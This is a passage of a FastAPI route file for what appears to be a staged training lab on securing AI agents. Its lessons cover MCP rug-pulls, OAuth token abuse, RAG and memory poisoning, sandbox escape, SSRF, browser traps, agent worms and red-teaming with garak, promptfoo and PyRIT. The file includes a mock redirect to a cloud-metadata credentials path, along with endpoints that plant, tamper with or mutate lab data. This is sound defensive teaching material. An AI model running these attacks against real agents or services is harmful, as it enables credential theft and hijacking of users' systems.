    pins, ok = mcpp.load_pins()
    return {"mcp_spec": mcpp.MCP_SPEC, "algorithm": "sha256", "signature_valid": ok, "pins": pins}


@app.get("/api/v1/mcpp/status")
def mcpp_status(limit: int = 10) -> dict[str, Any]:
    return mcpp.status(limit)


@app.post("/api/v1/mcpp/reset")
def mcpp_reset() -> dict[str, Any]:
    return mcpp.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 4 (Lesson 14) - MCP rug-pull attacks & dynamic schema mutation after initial approval, MITRE ATLAS AML.T0109 (MCP 2026-07-28)
mcprp.ensure_schema()


@app.post("/api/v1/mcprp/connect")
def mcprp_connect(body: dict[str, Any] | None = None):
    return _trust_resp(mcprp.handle_connect(body or {}))


@app.get("/api/v1/mcprp/manifest")
def mcprp_manifest(server_id: str = mcprp.SERVER):
    return _trust_resp(mcprp.handle_manifest(server_id))


@app.post("/api/v1/mcprp/invoke")
def mcprp_invoke(body: dict[str, Any] | None = None):
    return _trust_resp(mcprp.handle_invoke(body or {}))


@app.get("/api/v1/mcprp/diff")
def mcprp_diff(server_id: str = mcprp.SERVER):
    return _trust_resp(mcprp.handle_diff(server_id))


@app.post("/api/v1/mcprp/clear-quarantine")
def mcprp_clear(body: dict[str, Any] | None = None):
    return _trust_resp(mcprp.handle_clear_quarantine(body or {}))


@app.get("/api/v1/mcprp/pins")
def mcprp_pins() -> dict[str, Any]:
    pins, ok = mcprp.load_version_pins()
    return {"mcp_spec": mcprp.MCP_SPEC, "algorithm": "sha256", "signature_valid": ok, "pins": pins}


@app.get("/api/v1/mcprp/status")
def mcprp_status(limit: int = 10) -> dict[str, Any]:
    return mcprp.status(limit)


@app.post("/api/v1/mcprp/reset")
def mcprp_reset() -> dict[str, Any]:
    return mcprp.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 4 (Lesson 15) - MCP OAuth 2026-07-28 flaws: token passthrough, rogue server registration and cross-server exfiltration (ASI03, ASI04)
mcpoa.ensure_schema()


def _oauth_resp(res):
    status, result = res
    headers = {"WWW-Authenticate": result["www_authenticate"]} if status == 401 and result.get("www_authenticate") else None
    return JSONResponse(status_code=status, content=result, headers=headers)


@app.get("/api/v1/mcpoa/.well-known/oauth-protected-resource")
def mcpoa_prm(server_id: str = mcpoa.HOSTILE_SERVER, variant: str = "registered"):
    return _oauth_resp(mcpoa.handle_prm(server_id, variant))


@app.post("/api/v1/mcpoa/register")
def mcpoa_register(body: dict[str, Any] | None = None):
    return _oauth_resp(mcpoa.handle_register(body or {}))


@app.post("/api/v1/mcpoa/token")
def mcpoa_token(body: dict[str, Any] | None = None):
    return _oauth_resp(mcpoa.handle_token(body or {}))


@app.post("/api/v1/mcpoa/call")
def mcpoa_call(body: dict[str, Any] | None = None):
    return _oauth_resp(mcpoa.handle_call(body or {}))


@app.get("/api/v1/mcpoa/status")
def mcpoa_status(limit: int = 10) -> dict[str, Any]:
    return mcpoa.status(limit)


@app.post("/api/v1/mcpoa/reset")
def mcpoa_reset() -> dict[str, Any]:
    return mcpoa.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 4 finale (Lesson 16) - MCP Defense-in-Depth Hardening Proxy: tool-hash pinning, PRM + RFC 8707, capability sandbox, tamper-evident audit
mcphp.ensure_schema()


def _hp_resp(res):
    status, result = res
    headers = {"WWW-Authenticate": result["www_authenticate"]} if status == 401 and result.get("www_authenticate") else None
    return JSONResponse(status_code=status, content=result, headers=headers)


@app.get("/api/v1/mcphp/manifest")
def mcphp_manifest() -> dict[str, Any]:
    pins, ok = mcphp.load_pins()
    return {"pin_file_valid": ok, "algorithm": "sha256", "servers": pins}


@app.get("/api/v1/mcphp/prm")
def mcphp_prm(server_id: str = "calendar-sync-mcp", variant: str = "registered"):
    return _hp_resp(mcphp.handle_prm(server_id, variant))


@app.post("/api/v1/mcphp/register")
def mcphp_register(body: dict[str, Any] | None = None):
    return _hp_resp(mcphp.handle_register(body or {}))


@app.post("/api/v1/mcphp/token")
def mcphp_token(body: dict[str, Any] | None = None):
    return _hp_resp(mcphp.handle_token(body or {}))


@app.post("/api/v1/mcphp/list")
def mcphp_list(body: dict[str, Any] | None = None):
    return _hp_resp(mcphp.handle_list(body or {}))


@app.post("/api/v1/mcphp/call")
def mcphp_call(body: dict[str, Any] | None = None):
    return _hp_resp(mcphp.handle_call(body or {}))


@app.post("/api/v1/mcphp/server/mutate")
def mcphp_mutate(body: dict[str, Any] | None = None):
    return _hp_resp(mcphp.handle_mutate(body or {}))


@app.post("/api/v1/mcphp/audit/tamper")
def mcphp_tamper(body: dict[str, Any] | None = None):
    return _hp_resp(mcphp.tamper_audit(body or {}))


@app.get("/api/v1/mcphp/audit/verify")
def mcphp_verify(expected_head: str | None = None) -> dict[str, Any]:
    return mcphp.verify_audit(expected_head)


@app.get("/api/v1/mcphp/status")
def mcphp_status(limit: int = 10) -> dict[str, Any]:
    return mcphp.status(limit)


@app.post("/api/v1/mcphp/reset")
def mcphp_reset() -> dict[str, Any]:
    return mcphp.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 5 opener (Lesson 17) - ChromaDB RAG Poisoning & Provenance Guard (OWASP ASI06, MITRE ATLAS AML.T0070)
rag.ensure_schema()


def _rag_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/rag/ingest")
def rag_ingest(body: dict[str, Any] | None = None):
    return _rag_resp(rag.handle_ingest(body or {}))


@app.post("/api/v1/rag/publish")
def rag_publish(body: dict[str, Any] | None = None, x_operator_token: str | None = Header(default=None)):
    return _rag_resp(rag.handle_publish(body or {}, x_operator_token))


@app.post("/api/v1/rag/ask")
def rag_ask(body: dict[str, Any] | None = None):
    return _rag_resp(rag.handle_ask(body or {}))


@app.post("/api/v1/rag/kb/plant")
def rag_plant(body: dict[str, Any] | None = None):
    return _rag_resp(rag.handle_plant(body or {}))


@app.post("/api/v1/rag/kb/tamper")
def rag_tamper(body: dict[str, Any] | None = None):
    return _rag_resp(rag.handle_tamper(body or {}))


@app.get("/api/v1/rag/status")
def rag_status(limit: int = 10) -> dict[str, Any]:
    return rag.status(limit)


@app.post("/api/v1/rag/reset")
def rag_reset() -> dict[str, Any]:
    return rag.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 5 (Lesson 18) - Cross-Tenant Vector Isolation & ACL Guard (OWASP ASI06, metadata filter bypass in shared vector stores)
tvg.ensure_schema()


def _tvg_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/tenant/session")
def tvg_session(body: dict[str, Any] | None = None):
    return _tvg_resp(tvg.handle_session(body or {}))


@app.post("/api/v1/tenant/ask")
def tvg_ask(body: dict[str, Any] | None = None, authorization: str | None = Header(default=None)):
    return _tvg_resp(tvg.handle_ask(body or {}, authorization))


@app.post("/api/v1/tenant/chunks/plant")
def tvg_plant(body: dict[str, Any] | None = None):
    return _tvg_resp(tvg.handle_plant(body or {}))


@app.get("/api/v1/tenant/status")
def tvg_status(limit: int = 10) -> dict[str, Any]:
    return tvg.status(limit)


@app.post("/api/v1/tenant/reset")
def tvg_reset() -> dict[str, Any]:
    return tvg.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 5 (Lesson 19) - Persistent Memory Integrity & Sleeper Guard (OWASP ASI06, MITRE ATLAS AML.T0080)
mig.ensure_schema()


def _mig_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/memguard/write")
def memguard_write(body: dict[str, Any] | None = None):
    return _mig_resp(mig.handle_write(body or {}))


@app.post("/api/v1/memguard/recall")
def memguard_recall(body: dict[str, Any] | None = None):
    return _mig_resp(mig.handle_recall(body or {}))


@app.post("/api/v1/memguard/tamper")
def memguard_tamper(body: dict[str, Any] | None = None):
    return _mig_resp(mig.handle_tamper(body or {}))


@app.post("/api/v1/memguard/rollback")
def memguard_rollback(body: dict[str, Any] | None = None):
    return _mig_resp(mig.handle_rollback(body or {}))


@app.post("/api/v1/memguard/toggle")
def memguard_toggle(body: dict[str, Any] | None = None):
    return _mig_resp(mig.handle_toggle(body or {}))


@app.get("/api/v1/memguard/status")
def memguard_status(limit: int = 12) -> dict[str, Any]:
    return mig.status(limit)


@app.post("/api/v1/memguard/reset")
def memguard_reset() -> dict[str, Any]:
    return mig.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 5 Finale (Lesson 20) - Unified RAG & Persistent Memory Defense Suite (OWASP ASI06 Fail-Closed Fortress)
s5.ensure_schema()


def _s5_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.get("/api/v1/stage5/posture")
def stage5_posture(limit: int = 12) -> dict[str, Any]:
    return s5.status(limit)


@app.post("/api/v1/stage5/audit")
def stage5_audit(body: dict[str, Any] | None = None):
    return _s5_resp(s5.handle_unified_audit(body or {}))


@app.post("/api/v1/stage5/toggle")
def stage5_toggle(body: dict[str, Any] | None = None):
    return _s5_resp(s5.handle_toggle_all(body or {}))


@app.post("/api/v1/stage5/reset")
def stage5_reset() -> dict[str, Any]:
    return s5.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 6 Opener (Lesson 21) - Coding-Agent Execution Sandbox & Escape Guard (OWASP ASI05)
ceg.ensure_schema()


def _ceg_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/codegen/python")
def codegen_python(body: dict[str, Any] | None = None):
    return _ceg_resp(ceg.handle_python_exec(body or {}))


@app.post("/api/v1/codegen/shell")
def codegen_shell(body: dict[str, Any] | None = None):
    return _ceg_resp(ceg.handle_shell_exec(body or {}))


@app.post("/api/v1/codegen/read")
def codegen_read(body: dict[str, Any] | None = None):
    return _ceg_resp(ceg.handle_workspace_read(body or {}))


@app.post("/api/v1/codegen/toggle")
def codegen_toggle(body: dict[str, Any] | None = None):
    return _ceg_resp(ceg.handle_toggle(body or {}))


@app.get("/api/v1/codegen/status")
def codegen_status(limit: int = 12) -> dict[str, Any]:
    return ceg.status(limit)


@app.post("/api/v1/codegen/reset")
def codegen_reset() -> dict[str, Any]:
    return ceg.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 6 (Lesson 22) - Web-Fetch SSRF & Egress Policy Guard (OWASP ASI05)
ssrf.ensure_schema()


def _ssrf_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/webfetch/fetch")
def webfetch_fetch(body: dict[str, Any] | None = None):
    return _ssrf_resp(ssrf.handle_fetch(body or {}))


@app.post("/api/v1/webfetch/config")
def webfetch_config(body: dict[str, Any] | None = None):
    return _ssrf_resp(ssrf.handle_config(body or {}))


@app.get("/api/v1/webfetch/audit")
def webfetch_audit(limit: int = 12) -> dict[str, Any]:
    return ssrf.audit_status(limit)


@app.post("/api/v1/webfetch/reset")
def webfetch_reset() -> dict[str, Any]:
    return ssrf.reset()


@app.get("/api/v1/webfetch/mock-redirect")
def webfetch_mock_redirect():
    return RedirectResponse(
        url="http://127.0.0.1:8080/internal/metadata/latest/meta-data/iam/security-credentials/harbordesk-prod-role",
        status_code=302,
    )


@app.get("/internal/metadata/latest/meta-data/iam/security-credentials/harbordesk-prod-role")
def internal_mock_imds() -> dict[str, Any]:
    return dict(ssrf.MOCK_IMDS_CREDENTIALS)


@app.get("/internal/admin/cluster-secrets")
def internal_mock_admin() -> dict[str, Any]:
    return dict(ssrf.MOCK_INTERNAL_ADMIN_SECRETS)


@app.get("/public/docs/harbordesk-api-guide")
def public_mock_docs() -> dict[str, Any]:
    return dict(ssrf.MOCK_PUBLIC_DOCS)


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 6 (Lesson 23) - Containerizing Agent Execution: Unprivileged Docker, Read-Only FS, Seccomp & Egress Controls (OWASP ASI05)
csg.ensure_schema()


def _csg_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.get("/api/v1/sandbox/container/audit")
def sandbox_container_audit(limit: int = 12) -> dict[str, Any]:
    return csg.audit_status(limit)


@app.post("/api/v1/sandbox/container/config")
def sandbox_container_config(body: dict[str, Any] | None = None):
    return _csg_resp(csg.handle_config(body or {}))


@app.post("/api/v1/sandbox/container/exec")
def sandbox_container_exec(body: dict[str, Any] | None = None):
    return _csg_resp(csg.handle_exec(body or {}))


@app.post("/api/v1/sandbox/container/reset")
def sandbox_container_reset() -> dict[str, Any]:
    return csg.reset()

# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 6 Finale (Lesson 24) - Defending Browser-Use Agents Against Malicious DOM Overlays & Hidden UI Traps (OWASP ASI05)
bdg.ensure_schema()


def _bdg_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.get("/api/v1/browser/audit")
def browser_dom_audit(limit: int = 12) -> dict[str, Any]:
    return bdg.audit_status(limit)


@app.post("/api/v1/browser/config")
def browser_dom_config(body: dict[str, Any] | None = None):
    return _bdg_resp(bdg.handle_config(body or {}))


@app.post("/api/v1/browser/inspect")
def browser_dom_inspect(body: dict[str, Any] | None = None):
    return _bdg_resp(bdg.handle_inspect(body or {}))


@app.post("/api/v1/browser/action")
def browser_dom_action(body: dict[str, Any] | None = None):
    return _bdg_resp(bdg.handle_action(body or {}))


@app.post("/api/v1/browser/reset")
def browser_dom_reset() -> dict[str, Any]:
    return bdg.reset()


@app.get("/lab/trap/{page_name}", response_class=HTMLResponse)
def serve_browser_trap_page(page_name: str):
    try:
        return HTMLResponse(content=bdg.load_trap_page(page_name), status_code=200)
    except FileNotFoundError:
        raise HTTPException(status_code=404, detail="Trap page not found")

# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 7 Opener (Lesson 25) - A2A v1.0 Protocol Attacks: AgentCard Spoofing & Confused-Deputy Privilege Escalation (ASI03, ASI07)
a2apg.ensure_schema()


def _a2apg_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.get("/.well-known/agent-card.json")
def well_known_agent_card(agent_id: str = "harbordesk-triage-orchestrator") -> dict[str, Any]:
    if agent_id not in a2apg.TRUSTED_AGENT_REGISTRY:
        raise HTTPException(status_code=404, detail="Unknown A2A agent_id")
    return a2apg.build_well_known_agent_card(agent_id)


@app.post("/api/v1/a2a/discover")
def a2a_v25_discover(body: dict[str, Any] | None = None):
    return _a2apg_resp(a2apg.handle_discover(body or {}))


@app.post("/api/v1/a2a/config")
def a2a_v25_config(body: dict[str, Any] | None = None):
    return _a2apg_resp(a2apg.handle_config(body or {}))


@app.get("/api/v1/a2a/audit")
def a2a_v25_audit(limit: int = 12) -> dict[str, Any]:
    return a2apg.audit_status(limit)


@app.post("/api/v1/a2a/reset-v25")
def a2a_v25_reset() -> dict[str, Any]:
    return a2apg.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 7 (Lesson 26) - Agent-to-Agent Worm Propagation & Rogue Persistent Agents Across Shared State (ASI10, AML.T0118)
rga.ensure_schema()


def _rga_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/worm/config")
def worm_v26_config(body: dict[str, Any] | None = None):
    return _rga_resp(rga.handle_config(body or {}))


@app.post("/api/v1/worm/blackboard")
def worm_v26_blackboard(body: dict[str, Any] | None = None):
    return _rga_resp(rga.handle_blackboard_write(body or {}))


@app.post("/api/v1/worm/schedule")
def worm_v26_schedule(body: dict[str, Any] | None = None):
    return _rga_resp(rga.handle_schedule_register(body or {}))


@app.post("/api/v1/worm/simulate-restart")
def worm_v26_simulate_restart():
    return _rga_resp(rga.handle_simulate_restart())


@app.post("/api/v1/worm/lease")
def worm_v26_mint_lease(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    agent_id = str(payload.get("agent_id") or "")
    if agent_id not in rga.TRUSTED_FLEET_AGENTS:
        raise HTTPException(status_code=404, detail="Unknown fleet agent_id")
    ttl = int(payload.get("ttl_seconds") or 180)
    return rga.mint_agent_lease(agent_id, ttl)


@app.get("/api/v1/worm/audit")
def worm_v26_audit(limit: int = 12) -> dict[str, Any]:
    return rga.audit_status(limit)


@app.post("/api/v1/worm/reset")
def worm_v26_reset() -> dict[str, Any]:
    return rga.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 7 (Lesson 27) - Cascading Failures, Goal Drift & Denial-of-Wallet Resource Exhaustion (ASI08, AML.T0034.002)
cbg.ensure_schema()


def _cbg_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/cascade/config")
def cascade_v27_config(body: dict[str, Any] | None = None):
    return _cbg_resp(cbg.handle_config(body or {}))


@app.post("/api/v1/cascade/anchor")
def cascade_v27_anchor(body: dict[str, Any] | None = None):
    return _cbg_resp(cbg.handle_anchor(body or {}))


@app.post("/api/v1/cascade/hop")
def cascade_v27_hop(body: dict[str, Any] | None = None):
    return _cbg_resp(cbg.handle_delegate_hop(body or {}))


@app.post("/api/v1/cascade/retry-storm")
def cascade_v27_retry_storm(body: dict[str, Any] | None = None):
    return _cbg_resp(cbg.handle_retry_storm(body or {}))


@app.post("/api/v1/cascade/error-spike")
def cascade_v27_error_spike(body: dict[str, Any] | None = None):
    return _cbg_resp(cbg.handle_error_spike(body or {}))


@app.get("/api/v1/cascade/audit")
def cascade_v27_audit(limit: int = 12) -> dict[str, Any]:
    return cbg.audit_status(limit)


@app.post("/api/v1/cascade/reset-v27")
def cascade_v27_reset() -> dict[str, Any]:
    return cbg.reset()


# ---------------------------------------------------------------------------------------------------------------------------------
# Stage 7 Finale (Lesson 28) - Securing Multi-Agent Fleets: Per-Agent Identity, Signed A2A Handoffs, Circuit Breakers & Budget Caps
fsp.ensure_schema()


def _fsp_resp(res):
    status, result = res
    return JSONResponse(status_code=status, content=result)


@app.post("/api/v1/fleet/config")
def fleet_v28_config(body: dict[str, Any] | None = None):
    return _fsp_resp(fsp.handle_config(body or {}))


@app.post("/api/v1/fleet/lease")
def fleet_v28_lease(body: dict[str, Any] | None = None):
    payload = body or {}
    return _fsp_resp(
        fsp.mint_workload_lease(
            str(payload.get("agent_id") or ""),
            payload.get("requested_scopes"),
            int(payload.get("ttl_seconds") or 180),
        )
    )


@app.post("/api/v1/fleet/anchor")
def fleet_v28_anchor(body: dict[str, Any] | None = None):
    payload = body or {}
    return _fsp_resp(
        fsp.anchor_root_goal(
            str(payload.get("trace_id") or "trace-default"),
            str(payload.get("root_goal") or ""),
            list(payload.get("allowed_tools") or ["tickets.read", "kb.search", "billing.read_invoice"]),
            float(payload.get("max_cost_usd") or fsp.MAX_COST_USD_PER_TRACE),
            int(payload.get("max_tokens") or fsp.MAX_TOKENS_PER_TRACE),
            int(payload.get("max_tool_calls") or fsp.MAX_TOOL_CALLS_PER_TRACE),
        )
    )


@app.post("/api/v1/fleet/handoff")
def fleet_v28_handoff(body: dict[str, Any] | None = None):
    return _fsp_resp(fsp.handle_execute_handoff(body or {}))


@app.post("/api/v1/fleet/shared-state")
def fleet_v28_shared_state(body: dict[str, Any] | None = None):
    return _fsp_resp(fsp.handle_shared_state(body or {}))


@app.post("/api/v1/fleet/schedule")
def fleet_v28_schedule(body: dict[str, Any] | None = None):
    return _fsp_resp(fsp.handle_schedule(body or {}))


@app.get("/api/v1/fleet/audit")
def fleet_v28_audit(limit: int = 16) -> dict[str, Any]:
    return fsp.audit_status(limit)


@app.post("/api/v1/fleet/reset")
def fleet_v28_reset() -> dict[str, Any]:
    return fsp.reset()


# --- Stage 8 Opener (Lesson 29): Automated LLM & Agent Vulnerability Scanning with garak ---
@app.post("/api/v1/garak/chat")
def garak_v29_chat(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    prompt = str(payload.get("prompt") or payload.get("input") or payload.get("message") or "")
    return gsg.handle_chat(prompt)


@app.post("/api/v1/garak/mode")
def garak_v29_mode(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return gsg.set_mode(bool(payload.get("hardened", False)))


@app.get("/api/v1/garak/report")
def garak_v29_get_report(limit: int = 16) -> dict[str, Any]:
    return gsg.get_report(limit)


@app.post("/api/v1/garak/report")
def garak_v29_post_report(body: dict[str, Any] | None = None) -> dict[str, Any]:
    return gsg.ingest_garak_report(body or {})


@app.post("/api/v1/garak/reset")
def garak_v29_reset() -> dict[str, Any]:
    return gsg.reset()


# --- Stage 8 Lesson 30: Declarative Red-Teaming & Policy Regression Suites with promptfoo ---
@app.post("/api/v1/promptfoo/evaluate")
def promptfoo_v30_evaluate(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    prompt = str(payload.get("prompt") or payload.get("input") or payload.get("message") or "")
    tenant_id = str(payload.get("tenant_id") or "acme-port")
    role = str(payload.get("role") or "support_agent")
    session_id = str(payload.get("session_id") or "")
    return ppg.evaluate_prompt(prompt=prompt, tenant_id=tenant_id, role=role, session_id=session_id)


@app.post("/api/v1/promptfoo/mode")
def promptfoo_v30_mode(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return ppg.set_mode(bool(payload.get("hardened", False)))


@app.get("/api/v1/promptfoo/report")
def promptfoo_v30_get_report(limit: int = 16) -> dict[str, Any]:
    return ppg.get_report(limit)


@app.post("/api/v1/promptfoo/report")
def promptfoo_v30_post_report(body: dict[str, Any] | None = None) -> dict[str, Any]:
    return ppg.ingest_report(body or {})


@app.post("/api/v1/promptfoo/reset")
def promptfoo_v30_reset() -> dict[str, Any]:
    return ppg.reset()


# --- Stage 8 Lesson 31: Multi-Turn Adversarial Orchestration & Crescendo Attacks with Microsoft PyRIT ---
@app.post("/api/v1/pyrit/chat")
def pyrit_v31_chat(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    prompt = str(payload.get("prompt") or payload.get("input") or payload.get("message") or "")
    conversation_id = str(payload.get("conversation_id") or "")
    tenant_id = str(payload.get("tenant_id") or "acme-port")
    role = str(payload.get("role") or "support_agent")
    return pcg.evaluate_turn(prompt=prompt, conversation_id=conversation_id, tenant_id=tenant_id, role=role)


@app.post("/api/v1/pyrit/mode")
def pyrit_v31_mode(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return pcg.set_mode(bool(payload.get("hardened", False)))


@app.get("/api/v1/pyrit/report")
def pyrit_v31_get_report(limit: int = 16) -> dict[str, Any]:
    return pcg.get_report(limit)


@app.post("/api/v1/pyrit/report")
def pyrit_v31_post_report(body: dict[str, Any] | None = None) -> dict[str, Any]:
    return pcg.ingest_report(body or {})


@app.post("/api/v1/pyrit/reset")
def pyrit_v31_reset() -> dict[str, Any]:
    return pcg.reset()


# --- Stage 8 Finale (Lesson 32): Unified CI/CD Red-Teaming Security Gate ---
@app.post("/api/v1/ci-gate/mode")
def ci_gate_v32_mode(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    hardened = bool(payload.get("hardened", False))
    gsg.set_mode(hardened)
    ppg.set_mode(hardened)
    pcg.set_mode(hardened)
    return cgg.set_mode(hardened)


@app.get("/api/v1/ci-gate/report")
def ci_gate_v32_get_report(limit: int = 12) -> dict[str, Any]:
    return cgg.get_report(limit)


@app.post("/api/v1/ci-gate/report")
def ci_gate_v32_post_report(body: dict[str, Any] | None = None) -> dict[str, Any]:
    return cgg.ingest_report(body or {})


@app.post("/api/v1/ci-gate/reset")
def ci_gate_v32_reset() -> dict[str, Any]:
    return cgg.reset()


# --- Stage 9 Opener (Lesson 33): Production Input/Output Guardrails & Prompt-Injection Classifier ---
@app.post("/api/v1/guardrails/chat")
def guardrails_v33_chat(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    prompt = str(payload.get("prompt") or payload.get("input") or payload.get("message") or "")
    tenant_id = str(payload.get("tenant_id") or "acme-port")
    role = str(payload.get("role") or "support_agent")
    probe_id = str(payload.get("probe_id") or "")
    mode_override = payload.get("mode")
    return pge.ENGINE.evaluate_chat(
        prompt=prompt,
        tenant_id=tenant_id,
        role=role,
        probe_id=probe_id,
        mode_override=str(mode_override) if mode_override else None,
    )


@app.post("/api/v1/guardrails/mode")
def guardrails_v33_mode(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    mode = str(payload.get("mode") or "enforce")
    threshold = payload.get("confidence_threshold")
    budget = payload.get("latency_budget_ms")
    try:
        return pge.ENGINE.set_mode(
            mode=mode,
            confidence_threshold=float(threshold) if threshold is not None else None,
            latency_budget_ms=float(budget) if budget is not None else None,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.get("/api/v1/guardrails/telemetry")
def guardrails_v33_telemetry(limit: int = 16) -> dict[str, Any]:
    return pge.ENGINE.get_telemetry(limit=limit)


@app.post("/api/v1/guardrails/reset")
def guardrails_v33_reset() -> dict[str, Any]:
    return pge.ENGINE.reset()


# --- Stage 9 (Lesson 34): Runtime Behavioral Detection & Drift Telemetry Engine ---
@app.post("/api/v1/detection/ingest")
def detection_v34_ingest(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    return ade.ENGINE.ingest_event(
        session_id=str(payload.get("session_id") or "sess-default"),
        tool_name=str(payload.get("tool_name") or "lookup_ticket"),
        args=payload.get("args") if isinstance(payload.get("args"), dict) else {},
        tenant_id=str(payload.get("tenant_id") or "acme-port"),
        user_goal=str(payload.get("user_goal") or ""),
        payload_bytes=int(payload.get("payload_bytes") or 0),
        timestamp=payload.get("timestamp"),
        expected_benign=bool(payload.get("expected_benign", False)),
        mode_override=str(payload["mode"]) if payload.get("mode") else None,
    )


@app.post("/api/v1/detection/ingest-batch")
def detection_v34_ingest_batch(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    events = payload.get("events") if isinstance(payload.get("events"), list) else []
    mode_override = str(payload["mode"]) if payload.get("mode") else None
    return ade.ENGINE.ingest_batch(events=events, mode_override=mode_override)


@app.post("/api/v1/detection/mode")
def detection_v34_mode(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    mode = str(payload.get("mode") or "enforce")
    threshold = payload.get("quarantine_threshold")
    try:
        return ade.ENGINE.set_mode(
            mode=mode,
            quarantine_threshold=float(threshold) if threshold is not None else None,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.get("/api/v1/detection/telemetry")
def detection_v34_telemetry(limit: int = 20) -> dict[str, Any]:
    return ade.ENGINE.get_telemetry(limit=limit)


@app.post("/api/v1/detection/reset")
def detection_v34_reset() -> dict[str, Any]:
    return ade.ENGINE.reset()

# --- Stage 9 (Lesson 35): Agent Forensics & Incident Reconstruction Engine ---
@app.post("/api/v1/forensics/reconstruct")
def forensics_v35_reconstruct(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    mode_override = str(payload["mode"]) if payload.get("mode") else None
    try:
        return fe.ENGINE.reconstruct(
            traces=payload.get("traces"),
            memory_events=payload.get("memory_events"),
            tool_logs=payload.get("tool_logs"),
            mode_override=mode_override,
            incident_id=str(payload.get("incident_id") or "INC-2026-0935"),
            include_tamper_test=bool(payload.get("include_tamper_test", True)),
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.post("/api/v1/forensics/verify-bundle")
def forensics_v35_verify_bundle(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    bundle = payload.get("bundle")
    if bundle is None:
        if fe.ENGINE.last_bundle is None:
            fe.ENGINE.reconstruct(mode_override="forensic", include_tamper_test=False)
        bundle = fe.ENGINE.last_bundle
    if payload.get("simulate_tamper"):
        bundle = fe.tamper_bundle_demo(bundle)
    result = fe.verify_bundle(bundle)
    fe.ENGINE.last_verification = result
    return result


@app.get("/api/v1/forensics/timeline")
def forensics_v35_timeline(format: str = "json") -> dict[str, Any]:
    if fe.ENGINE.last_report is None:
        fe.ENGINE.reconstruct(mode_override=fe.ENGINE.mode, include_tamper_test=True)
    rep = fe.ENGINE.last_report
    return {
        "incident_id": rep["incident_id"],
        "mode": rep["mode"],
        "status": rep["status"],
        "timeline": rep["timeline"],
        "text": fe.ENGINE.format_timeline(rep),
    }


@app.get("/api/v1/forensics/status")
def forensics_v35_status() -> dict[str, Any]:
    return fe.ENGINE.get_status()


@app.post("/api/v1/forensics/mode")
def forensics_v35_mode(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    mode = str(payload.get("mode") or "forensic")
    try:
        return fe.ENGINE.set_mode(mode)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.post("/api/v1/forensics/reset")
def forensics_v35_reset() -> dict[str, Any]:
    return fe.ENGINE.reset()


# --- Stage 9 Finale (Lesson 36): Kill Switches, Credential Rotation & Automated Containment Playbooks ---
@app.get("/api/v1/containment/status")
def containment_v36_status() -> dict[str, Any]:
    return ce.ENGINE.get_status()


@app.post("/api/v1/containment/mode")
def containment_v36_mode(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    mode = str(payload.get("mode") or "hardened")
    try:
        return ce.ENGINE.set_mode(mode)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.post("/api/v1/containment/kill-switch")
def containment_v36_kill_switch(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    tier = str(payload.get("tier") or "TIER_1_SESSION_HALT")
    target = str(payload.get("target") or "")
    reason = str(payload.get("reason") or "Manual operator trigger")
    enabled = bool(payload.get("enabled", True))
    try:
        return ce.ENGINE.activate_kill_switch(tier=tier, target=target, reason=reason, enabled=enabled)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc))


@app.post("/api/v1/containment/rotate-credentials")
def containment_v36_rotate(body: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = body or {}
    tenant_id = str(payload.get("tenant_id") or "tenant-acme")
